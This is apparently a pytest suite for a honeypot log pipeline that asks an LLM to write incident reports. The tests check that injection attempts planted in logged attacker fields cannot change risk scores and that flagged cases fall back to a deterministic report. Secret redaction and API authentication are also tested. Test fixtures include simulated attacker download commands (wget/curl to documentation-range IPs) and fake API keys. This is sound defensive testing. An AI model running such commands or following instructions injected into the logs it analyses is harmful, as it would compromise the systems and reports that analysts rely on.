from __future__ import annotations

import json
from pathlib import Path

import pytest
from fastapi.testclient import TestClient

from app.ingest_cowrie import parse_line
from app.llm_guard import (
    LLMBudgetGuard,
    build_context,
    build_llm_from_env,
    generate_report,
    redact_secrets,
    sanitize,
    validate_report,
)
from app.main import app
from app.pipeline import run_pipeline
from app.sessions import build_sessions
from eval.e4_faithfulness import compute_unsupported_claim_rate

CASES_PATH = Path(__file__).resolve().parent / "injection_cases.jsonl"

EXPECTED_CATEGORIES = {
    "command",
    "username",
    "url",
    "filename",
    "base64",
    "role_tag",
    "delimiter_ctrl",
    "context_stitching",
}


def _load_cases() -> list[dict]:
    return [
        json.loads(line)
        for line in CASES_PATH.read_text(encoding="utf-8").splitlines()
        if line.strip()
    ]


class _AdversarialFakeLLM:
    def __init__(self, payload: dict | str, campaign_id: str | None = None):
        self.payload = payload
        self.campaign_id = campaign_id
        self.calls = 0

    def complete(self, system: str, user: str) -> str:
        self.calls += 1
        if isinstance(self.payload, str):
            return self.payload
        data = dict(self.payload)
        if self.campaign_id:
            data.setdefault("campaign_id", self.campaign_id)
        return json.dumps(data)


class _ValidFakeLLM:
    def __init__(self, ctx: dict):
        self.ctx = ctx
        self.calls = 0

    def complete(self, system: str, user: str) -> str:
        self.calls += 1
        ev_ids = [e["id"] for e in self.ctx.get("evidence", [])[:1]]
        return json.dumps(
            {
                "campaign_id": self.ctx["campaign_id"],
                "summary": "Validated synthetic analysis.",
                "findings": [
                    {
                        "statement": "Observed payload transfer behavior in honeypot logs.",
                        "evidence_ids": ev_ids,
                    }
                ],
                "uncertainties": ["Attribution cannot be inferred solely from honeypot traffic."],
                "investigation_steps": ["Review evidence drawer items and block source IP."],
            }
        )


def test_injection_corpus_completeness():
    cases = _load_cases()
    assert len(cases) >= 30
    categories = {c["category"] for c in cases}
    assert categories == EXPECTED_CATEGORIES
    for c in cases:
        if c["category"] == "context_stitching":
            cmd_count = sum(
                1 for e in c["cowrie_lines"] if e.get("eventid") == "cowrie.command.input"
            )
            assert 3 <= cmd_count <= 5


@pytest.mark.parametrize("case", _load_cases(), ids=lambda c: c["id"])
def test_injection_case_blocked_and_deterministic_fields_unchanged(case: dict):
    events = [
        ev
        for raw in case["cowrie_lines"]
        if (ev := parse_line(json.dumps(raw), sensor_id="sensor-test")) is not None
    ]
    assert events, f"{case['id']} produced no parsed events"

    base = run_pipeline(events, llm=None)
    assert len(base) == 1, f"{case['id']} did not produce an incident"

    adv = _AdversarialFakeLLM(case["adversarial_payload"], campaign_id=base[0]["id"])
    attacked = run_pipeline(events, llm=adv)
    assert len(attacked) == 1

    # Risk score, deterministic rule hits, and flags must be byte-identical
    assert json.dumps(attacked[0]["risk"], sort_keys=True) == json.dumps(
        base[0]["risk"], sort_keys=True
    )
    assert json.dumps(attacked[0]["rule_hits"], sort_keys=True) == json.dumps(
        base[0]["rule_hits"], sort_keys=True
    )
    assert attacked[0]["flags"] == base[0]["flags"]

    if case["expect_injection_flag"]:
        flag_names = {f["flag"] for f in attacked[0]["flags"]}
        assert "possible_prompt_injection_attempt" in flag_names

    # Every adversarial payload in the corpus tries to violate schema, invent evidence/IOCs/ATT&CK
    assert attacked[0]["report"]["mode"] == "deterministic_fallback"


def test_secret_redaction_before_context_serialization():
    dirty = (
        "wget http://x/s?api_key=AIzaSyAbCdEfGhIjKlMnOpQrStUvWxYz1234 "
        "Authorization='Bearer top_secret_tok_987654' sk-proj1234567890abcdef "
        "token=ghp_1234567890abcdefghij"
    )
    cleaned = redact_secrets(dirty)
    assert "AIzaSy" not in cleaned
    assert "top_secret_tok_987654" not in cleaned
    assert "sk-proj1234567890abcdef" not in cleaned
    assert "ghp_1234567890abcdefghij" not in cleaned
    assert sanitize("cmd sk-secretkey1234567890") == "cmd [REDACTED_KEY]"


def test_max_output_bytes_rejected():
    ev = parse_line(
        json.dumps(
            {
                "eventid": "cowrie.command.input",
                "session": "sz1",
                "src_ip": "198.51.100.88",
                "timestamp": "2026-01-10T02:00:00Z",
                "input": "wget http://198.51.100.88/x",
            }
        ),
        sensor_id="s1",
    )
    assert ev is not None
    ss = build_sessions([ev])
    ctx = build_context("INC-SZ1", ss, [], [], [])
    huge = json.dumps(
        {
            "campaign_id": "INC-SZ1",
            "summary": "A" * 580,
            "findings": [{"statement": "B" * 280, "evidence_ids": [ev.event_id]}],
            "uncertainties": [],
            "investigation_steps": [],
        }
    )
    with pytest.raises(ValueError, match="max_output_bytes"):
        validate_report(huge, ctx, max_output_bytes=256)


def test_content_hash_cache_and_daily_budget_guard(tmp_path: Path):
    ev = parse_line(
        json.dumps(
            {
                "eventid": "cowrie.command.input",
                "session": "bud1",
                "src_ip": "198.51.100.90",
                "timestamp": "2026-01-10T03:00:00Z",
                "input": "curl http://198.51.100.90/a",
            }
        ),
        sensor_id="s1",
    )
    ev2 = parse_line(
        json.dumps(
            {
                "eventid": "cowrie.command.input",
                "session": "bud2",
                "src_ip": "198.51.100.91",
                "timestamp": "2026-01-10T03:01:00Z",
                "input": "curl http://198.51.100.91/b",
            }
        ),
        sensor_id="s1",
    )
    assert ev is not None and ev2 is not None
    ss = build_sessions([ev, ev2])
    ctx1 = build_context("INC-B1", [ss[0]], [], [], [])
    ctx2 = build_context("INC-B2", [ss[1]], [], [], [])

    guard = LLMBudgetGuard(
        db_path=str(tmp_path / "llm_cache.db"),
        max_daily_requests=1,
        max_daily_tokens=10_000,
    )
    llm1 = _ValidFakeLLM(ctx1)

    # First call consumes 1 request
    r1 = generate_report(ctx1, llm1, guard=guard)
    assert r1["mode"] == "llm_validated"
    assert llm1.calls == 1

    # Same context hits cache -> 0 new LLM calls, budget not consumed
    r1_cached = generate_report(ctx1, llm1, guard=guard)
    assert r1_cached["mode"] == "llm_validated"
    assert r1_cached.get("cached") is True
    assert llm1.calls == 1

    # Different context exceeds max_daily_requests=1 -> deterministic fallback
    llm2 = _ValidFakeLLM(ctx2)
    r2 = generate_report(ctx2, llm2, guard=guard)
    assert r2["mode"] == "deterministic_fallback"
    assert r2["reason"] == "budget_exceeded"
    assert llm2.calls == 0

    status = guard.status(provider="openai_compatible", key_configured=True, model="mock")
    assert status["requests_used"] == 1
    assert status["requests_remaining"] == 0
    assert status["cache_hits"] == 1
    assert status["fallback_count"] == 1
    assert status["key_configured"] is True


def test_provider_factory_default_none_and_mocked_adapters(monkeypatch: pytest.MonkeyPatch):
    # Even if keys exist in env, default TL_LLM_PROVIDER=none keeps LLM disabled
    monkeypatch.delenv("TL_LLM_PROVIDER", raising=False)
    monkeypatch.setenv("OPENAI_API_KEY", "sk-test-never-used")
    monkeypatch.setenv("GEMINI_API_KEY", "AIzaTestNeverUsed123456789")
    assert build_llm_from_env() is None

    # Mock Gemini HTTP endpoint (no real network call)
    monkeypatch.setenv("TL_LLM_PROVIDER", "gemini")
    client = build_llm_from_env()
    assert client is not None

    captured: dict = {}

    class _FakeResp:
        def raise_for_status(self):
            return None

        def json(self):
            return {"candidates": [{"content": {"parts": [{"text": '{"summary":"ok"}'}]}}]}

    def _fake_post(url, **kwargs):
        captured["url"] = url
        captured["kwargs"] = kwargs
        return _FakeResp()

    monkeypatch.setattr("app.llm_guard.requests.post", _fake_post)
    out = client.complete("sys", "usr")
    assert out == '{"summary":"ok"}'
    assert "generativelanguage.googleapis.com" in captured["url"]
    assert captured["kwargs"]["json"]["generationConfig"]["responseMimeType"] == "application/json"

    # Mock local OpenAI-compatible HTTP endpoint (e.g., Ollama / vLLM, no real network call)
    monkeypatch.setenv("TL_LLM_PROVIDER", "openai_compatible")
    monkeypatch.setenv("TL_LLM_BASE_URL", "http://127.0.0.1:11434/v1/chat/completions")
    monkeypatch.delenv("OPENAI_API_KEY", raising=False)
    oai = build_llm_from_env()
    assert oai is not None

    class _FakeOAIResp:
        def raise_for_status(self):
            return None

        def json(self):
            return {"choices": [{"message": {"content": '{"summary":"local"}'}}]}

    monkeypatch.setattr("app.llm_guard.requests.post", lambda url, **kw: _FakeOAIResp())
    assert oai.complete("sys", "usr") == '{"summary":"local"}'


def test_llm_status_and_injection_report_routes(tmp_path: Path, monkeypatch: pytest.MonkeyPatch):
    secret_val = "AIzaTestSecretValueShouldNeverAppear"
    monkeypatch.setenv("GEMINI_API_KEY", secret_val)
    monkeypatch.setenv("TL_LLM_PROVIDER", "none")

    missing_report = tmp_path / "missing_e5.json"
    monkeypatch.setenv("TL_INJECTION_REPORT_PATH", str(missing_report))
    monkeypatch.delenv("TL_API_TOKEN", raising=False)

    client = TestClient(app)
    res_status = client.get("/llm/status")
    assert res_status.status_code == 200
    body = res_status.json()
    assert body["provider"] == "none"
    assert isinstance(body["key_configured"], bool)
    assert "requests_used" in body and "requests_remaining" in body
    assert "tokens_used" in body and "tokens_remaining" in body
    assert "fallback_count" in body
    assert secret_val not in json.dumps(body)

    res_inj_missing = client.get("/security/injection-report")
    assert res_inj_missing.status_code == 200
    assert res_inj_missing.json()["available"] is False

    # Now write a sample injection report JSON and test authenticated access
    sample_e5 = {
        "mode": "FAKE_ADVERSARIAL",
        "total_cases": 32,
        "attack_successes": 0,
        "attack_success_rate": 0.0,
        "categories": {"command": {"total": 4, "blocked": 4}},
    }
    report_path = tmp_path / "e5_injection.json"
    report_path.write_text(json.dumps(sample_e5), encoding="utf-8")
    monkeypatch.setenv("TL_INJECTION_REPORT_PATH", str(report_path))
    monkeypatch.setenv("TL_API_TOKEN", "p5-test-token")

    assert client.get("/llm/status").status_code == 401
    assert client.get("/security/injection-report").status_code == 401
    assert client.get("/llm/status", headers={"Authorization": "Bearer wrong"}).status_code == 401

    auth_hdr = {"Authorization": "Bearer p5-test-token"}
    assert client.get("/llm/status", headers=auth_hdr).status_code == 200
    ok_inj = client.get("/security/injection-report", headers=auth_hdr)
    assert ok_inj.status_code == 200
    assert ok_inj.json()["available"] is True
    assert ok_inj.json()["summary"]["total_cases"] == 32


def test_e4_unsupported_claim_rate_calculation(tmp_path: Path):
    sheet = tmp_path / "ratings.csv"
    sheet.write_text(
        "incident_id,reviewer_rating,unsupported_claims_count\n"
        "INC-1,pass,0\n"
        "INC-2,fail,2\n"
        "INC-3,,\n",
        encoding="utf-8",
    )
    res = compute_unsupported_claim_rate(sheet)
    assert res["total_incidents"] == 3
    assert res["rated_incidents"] == 2
    assert res["total_unsupported_claims"] == 2
    assert res["unsupported_claim_rate"] == 1.0
    assert res["status"] == "RATED"
